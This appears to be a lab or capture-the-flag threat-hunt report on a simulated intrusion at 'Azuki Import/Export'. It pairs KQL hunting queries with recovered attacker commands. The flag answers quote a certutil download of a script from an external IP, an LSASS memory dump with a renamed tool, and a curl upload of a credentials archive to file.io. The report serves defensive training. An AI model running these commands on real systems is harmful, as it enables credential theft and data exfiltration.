# INCIDENT RESPONSE / THREAT HUNT REPORT

## INCIDENT BRIEF — Azuki Import/Export (梓貿易株式会社)

**Situation:**  
Initial access was established on November 19. Approximately 72 hours later, the attacker returned and conducted overnight activity involving lateral movement, credential access, data staging, compression, exfiltration, persistence, and anti-forensics actions targeting a critical file server.

**Company:**  
Azuki Import/Export (梓貿易株式会社) — Logistics & Trade

---

## GENERAL INFORMATION

| Field | Value |
|-----|------|
| Compromised Systems | azuki-sl, azuki-fileserver01 |
| Evidence Available | Microsoft Defender for Endpoint (MDE) |
| Investigation Window | 2025-11-19 → 2025-11-22 |

---

## EXECUTIVE SUMMARY

This investigation confirmed a full end-to-end intrusion lifecycle. The attacker re-entered the environment using valid credentials, pivoted to a file server, enumerated network resources and privileges, harvested credentials, staged and compressed sensitive administrative data, exfiltrated it to a public cloud service, established persistence using registry Run keys, and removed PowerShell history to evade forensic analysis.

---

## TABLE OF CONTENTS
- Incident Brief
- General Information
- Executive Summary
- Flag Breakdown (1–20)
- Incident Timeline
- MITRE ATT&CK Mapping
- DETECTION OPPORTUNITIES
- Conclusion
---

## 🚩 FLAG 1 — Initial Access: Return Connection Source

**Attack Phase:** Initial Access  
**MITRE Technique:** Valid Accounts (T1078)

**Finding:**  
The attacker returned using a new external IP after a dwell period.

```kql
DeviceLogonEvents
| where DeviceName contains "azuki"
| where LogonType in ("RemoteInteractive","Network","Interactive")
| summarize count() by RemoteIP
| order by count_ desc
````

**Answer:** `159.26.106.98`

![Flag 1](images\image.png)

---

## 🚩 FLAG 2 — Lateral Movement: Compromised Device

**Attack Phase:** Lateral Movement
**MITRE Technique:** Remote Services (T1021)

**Finding:**
Lateral movement targeted the file server.

```kql
DeviceLogonEvents
| where DeviceName contains "azuki"
| project TimeGenerated, DeviceName, AccountName, LogonType
```

**Answer:** `azuki-fileserver01`

![Flag 2](images\image.png)

---

## 🚩 FLAG 3 — Lateral Movement: Compromised Account

**Attack Phase:** Lateral Movement
**MITRE Technique:** Valid Accounts (T1078)

**Finding:**
Administrative account used during lateral movement.

```kql
let startTime = datetime(2025-11-22 00:00:00);
let endTime   = datetime(2025-11-22 06:00:00);

DeviceLogonEvents
| where TimeGenerated between (startTime .. endTime)
| where DeviceName == "azuki-fileserver01"
| project TimeGenerated, AccountName, LogonType, RemoteIP
| order by TimeGenerated asc
```

**Answer:** `fileadmin`

![Flag 3](images\image-1.png)

---

## 🚩 FLAG 4 — Discovery: Local Share Enumeration

**Attack Phase:** Discovery
**MITRE Technique:** Network Share Discovery (T1135)

**Finding:**
Local shares enumerated.

```kql
DeviceProcessEvents
| where DeviceName == "azuki-fileserver01"
| where ProcessCommandLine has "net"
| project TimeGenerated, FileName, ProcessCommandLine

```

**Answer:** `net share`

![Flag 4](images\image-2.png)

---

## 🚩 FLAG 5 — Discovery: Remote Share Enumeration

**Attack Phase:** Discovery
**MITRE Technique:** Network Share Discovery (T1135)

**Finding:**
Remote shares enumerated using UNC paths.

```kql
DeviceProcessEvents
| where DeviceName == "azuki-fileserver01"
| where ProcessCommandLine has "net"
| project TimeGenerated, FileName, ProcessCommandLine

```

**Answer:** `net view \\10.1.0.188`

![Flag 5](images\image-2.png)

---

## 🚩 FLAG 6 — Discovery: Privilege Enumeration

**Attack Phase:** Discovery
**MITRE Technique:** System Owner/User Discovery (T1033)

**Finding:**
User privileges enumerated.

```kql
let startTime = datetime(2025-11-22 00:00:00);
let endTime   = datetime(2025-11-22 06:00:00);

DeviceProcessEvents
| where TimeGenerated between (startTime .. endTime)
| where DeviceName == "azuki-fileserver01"
| where ProcessCommandLine has "whoami"
| project TimeGenerated, FileName, ProcessCommandLine
```

**Answer:** `whoami /all`

![Flag 6](images\image-3.png)

---

## 🚩 FLAG 7 — Discovery: Network Configuration

**Attack Phase:** Discovery
**MITRE Technique:** System Network Configuration Discovery (T1016)

**Finding:**
Full network configuration enumerated.

```kql
DeviceProcessEvents
| where DeviceName == "azuki-fileserver01"
| where ProcessCommandLine has "ipconfig"
```

**Answer:** `ipconfig /all`

![Flag 7](images\image-4.png)

---

## 🚩 FLAG 8 — Defense Evasion: Directory Hiding

**Attack Phase:** Defense Evasion
**MITRE Technique:** Hidden Files and Directories (T1564.001)

**Finding:**
Staging directory hidden.

```kql
DeviceProcessEvents
| where DeviceName == "azuki-fileserver01"
| where FileName == "attrib.exe"
```

**Answer:** `attrib +h +s C:\Windows\Logs\CBS`

![Flag 8](images\image-5.png)

---

## 🚩 FLAG 9 — Collection: Staging Directory

**Attack Phase:** Collection
**MITRE Technique:** Data Staging (T1074.001)

**Finding:**
Hidden staging directory identified.

**Answer:** `C:\Windows\Logs\CBS`

![Flag 9](images\image-5.png)

---

## 🚩 FLAG 10 — Ingress Tool Transfer: Script Download

**Attack Phase:** Execution
**MITRE Technique:** Ingress Tool Transfer (T1105)

**Finding:**
PowerShell script downloaded using a LOLBin.

```kql
DeviceProcessEvents
| where DeviceName == "azuki-fileserver01"
| where ProcessCommandLine has "certutil"
```

**Answer:**
`certutil.exe -urlcache -f http://78.141.196.6:7331/ex.ps1 C:\Windows\Logs\CBS\ex.ps1`

![Flag 10](images\image-6.png)

---

## 🚩 FLAG 11 — Credential File Discovery

**Attack Phase:** Credential Access
**MITRE Technique:** Unsecured Credentials (T1552)

```kql
let startTime = datetime(2025-11-22 00:00:00);
let endTime   = datetime(2025-11-22 06:00:00);

DeviceFileEvents
| where TimeGenerated between (startTime .. endTime)
| where FolderPath contains @"C:\Windows\Logs\CBS"
| project TimeGenerated, FileName, FolderPath
| order by TimeGenerated asc
```

**Answer:** `IT-Admin-Passwords.csv`

![Flag 11](images\image-7.png)

---

## 🚩 FLAG 12 — Collection: Recursive Copy

**Attack Phase:** Collection
**MITRE Techniques:** T1119, T1074.001

```kql
let startTime = datetime(2025-11-22 00:00:00);
let endTime   = datetime(2025-11-22 06:00:00);

DeviceProcessEvents
| where TimeGenerated between (startTime .. endTime)
| where DeviceName == "azuki-fileserver01"
| where ProcessCommandLine contains @"C:\Windows\Logs\CBS"
| project TimeGenerated, FileName, ProcessCommandLine
| order by TimeGenerated asc
```

**Answer:**
`xcopy.exe C:\FileShares\IT-Admin C:\Windows\Logs\CBS\it-admin /E /I /H /Y`

![Flag 12](images\image-8.png)

---

## 🚩 FLAG 13 — Collection: Compression

**Attack Phase:** Collection
**MITRE Technique:** Archive Collected Data (T1560.001)

```kql
DeviceProcessEvents
| where DeviceName == "azuki-fileserver01"
| where ProcessCommandLine has "tar"
```

**Answer:**
`tar.exe -czf C:\Windows\Logs\CBS\credentials.tar.gz -C C:\Windows\Logs\CBS\it-admin .`

![Flag 13](images\image-9.png)

---

## 🚩 FLAG 14 — Credential Access: Renamed Tool

**Attack Phase:** Credential Access
**MITRE Technique:** Masquerading (T1036.003)

```kql
DeviceFileEvents
| where FolderPath contains @"C:\Windows\Logs\CBS"
| where FileName endswith ".exe"
```

**Answer:** `pd.exe`

![Flag 14](images\image-10.png)

---

## 🚩 FLAG 15 — Credential Access: LSASS Dump

**Attack Phase:** Credential Access
**MITRE Technique:** LSASS Memory (T1003.001)

```kql
DeviceProcessEvents
| where ProcessCommandLine has "pd.exe"
```

**Answer:**
`pd.exe -accepteula -ma 876 C:\Windows\Logs\CBS\lsass.dmp`

![Flag 15](images\image-11.png)

---

## 🚩 FLAG 16 — Exfiltration: Upload Command

**Attack Phase:** Exfiltration
**MITRE Technique:** Exfiltration Over Web Service (T1567)

```kql
DeviceProcessEvents
| where ProcessCommandLine has "curl"
```

**Answer:**
`curl.exe -F file=@C:\Windows\Logs\CBS\credentials.tar.gz https://file.io`

![Flag 16](images\image-12.png)

---

## 🚩 FLAG 17 — Exfiltration: Cloud Service

**Attack Phase:** Exfiltration
**MITRE Technique:** Exfiltration to Cloud Storage (T1567.002)

**Answer:** `file.io`

![Flag 17](images\image-12.png)

---

## 🚩 FLAG 18 — Persistence: Registry Run Key

**Attack Phase:** Persistence
**MITRE Technique:** Registry Run Keys (T1547.001)

```kql
DeviceRegistryEvents
| where RegistryKey has @"CurrentVersion\Run"
```

**Answer:** `FileShareSync`

![Flag 18](images\image-13.png)

---

## 🚩 FLAG 19 — Persistence: Beacon Filename

**Attack Phase:** Persistence
**MITRE Technique:** Masquerading (T1036.005)

**Answer:** `svchost.ps1`

![Flag 19](images\image-13.png)

---

## 🚩 FLAG 20 — Anti-Forensics: History Deletion

**Attack Phase:** Defense Evasion
**MITRE Technique:** Clear Command History (T1070.003)

```kql
DeviceFileEvents
| where ActionType == "FileDeleted"
| where FileName contains "history"
```

**Answer:** `ConsoleHost_history.txt`

![Flag 20](images\image-14.png)

---

## INCIDENT TIMELINE (UTC)

| Time (UTC) | Event | Related Flag(s) |
|-----------|------|----------------|
| 2025-11-19 | Initial access established (prior compromise) | Pre-Incident |
| 2025-11-22 00:27 | Attacker returns from new external IP (159.26.106.98) | Flag 1 |
| 2025-11-22 00:28 | Successful logon to azuki-sl using valid credentials | Flag 1 |
| 2025-11-22 00:38 | Lateral movement initiated to azuki-fileserver01 | Flag 2 |
| 2025-11-22 00:40 | Administrative account `fileadmin` used on file server | Flag 3 |
| 2025-11-22 00:41 | Local share enumeration executed | Flag 4 |
| 2025-11-22 00:42 | Remote share enumeration via UNC paths | Flag 5 |
| 2025-11-22 00:44 | Privilege enumeration performed (`whoami /all`) | Flag 6 |
| 2025-11-22 00:46 | Network configuration enumerated (`ipconfig /all`) | Flag 7 |
| 2025-11-22 00:55 | Hidden staging directory created and concealed | Flag 8, 9 |
| 2025-11-22 01:05 | PowerShell script downloaded using certutil | Flag 10 |
| 2025-11-22 01:07 | Credential file created (`IT-Admin-Passwords.csv`) | Flag 11 |
| 2025-11-22 01:10 | Recursive copy of IT-Admin share into staging directory | Flag 12 |
| 2025-11-22 01:30 | Staged data compressed into archive | Flag 13 |
| 2025-11-22 02:24 | LSASS memory dumped using renamed tool | Flag 14, 15 |
| 2025-11-22 01:59–02:00 | Compressed data exfiltrated via curl | Flag 16, 17 |
| 2025-11-22 02:10 | Persistence established via Registry Run key | Flag 18, 19 |
| 2025-11-22 02:15 | PowerShell history file deleted | Flag 20 |

---

## MITRE ATT&CK MAPPING

| Tactic | Technique | ID | Evidence / Flag |
|------|---------|----|----------------|
| Initial Access | Valid Accounts | T1078 | External logon from 159.26.106.98 (Flag 1) |
| Lateral Movement | Remote Services (RDP) | T1021.001 | Pivot to azuki-fileserver01 (Flag 2) |
| Lateral Movement | Valid Accounts | T1078 | Use of `fileadmin` account (Flag 3) |
| Discovery | Network Share Discovery | T1135 | `net share`, `net view` (Flags 4, 5) |
| Discovery | System Owner/User Discovery | T1033 | `whoami /all` (Flag 6) |
| Discovery | System Network Configuration Discovery | T1016 | `ipconfig /all` (Flag 7) |
| Defense Evasion | Hidden Files and Directories | T1564.001 | `attrib +h +s` on CBS directory (Flag 8) |
| Collection | Data Staged: Local Data Staging | T1074.001 | CBS staging directory (Flag 9) |
| Execution | Ingress Tool Transfer | T1105 | certutil script download (Flag 10) |
| Credential Access | Unsecured Credentials | T1552 | CSV credential file creation (Flag 11) |
| Collection | Automated Collection | T1119 | Recursive xcopy of IT-Admin share (Flag 12) |
| Collection | Archive Collected Data | T1560.001 | tar compression of staged data (Flag 13) |
| Credential Access | Masquerading | T1036.003 | Renamed tool `pd.exe` (Flag 14) |
| Credential Access | OS Credential Dumping: LSASS Memory | T1003.001 | LSASS dump via pd.exe (Flag 15) |
| Exfiltration | Exfiltration Over Web Service | T1567 | curl upload command (Flag 16) |
| Exfiltration | Exfiltration to Cloud Storage | T1567.002 | file.io used for data transfer (Flag 17) |
| Persistence | Boot or Logon Autostart Execution: Registry Run Keys | T1547.001 | `FileShareSync` Run key (Flag 18) |
| Persistence | Masquerading: Match Legitimate Name | T1036.005 | `svchost.ps1` beacon (Flag 19) |
| Defense Evasion | Indicator Removal: Clear Command History | T1070.003 | PowerShell history deletion (Flag 20) |
---

## DETECTION OPPORTUNITIES

- Alert on `certutil.exe` downloading remote scripts
- Detect `attrib +h +s` applied to non-system directories
- Monitor `xcopy` or `robocopy` targeting administrative shares
- Alert on `curl.exe` outbound file uploads
- Detect registry Run key creation executing PowerShell scripts
---

## CONCLUSION

This investigation confirms a complete intrusion lifecycle involving credential theft, lateral movement, data exfiltration, persistence, and anti-forensics. Multiple detection and prevention opportunities were identified across credential hygiene, LOLBin abuse, and cloud-based exfiltration monitoring.

> ⚠️ This report is based on a lab/simulated environment and is intended for educational and portfolio purposes.


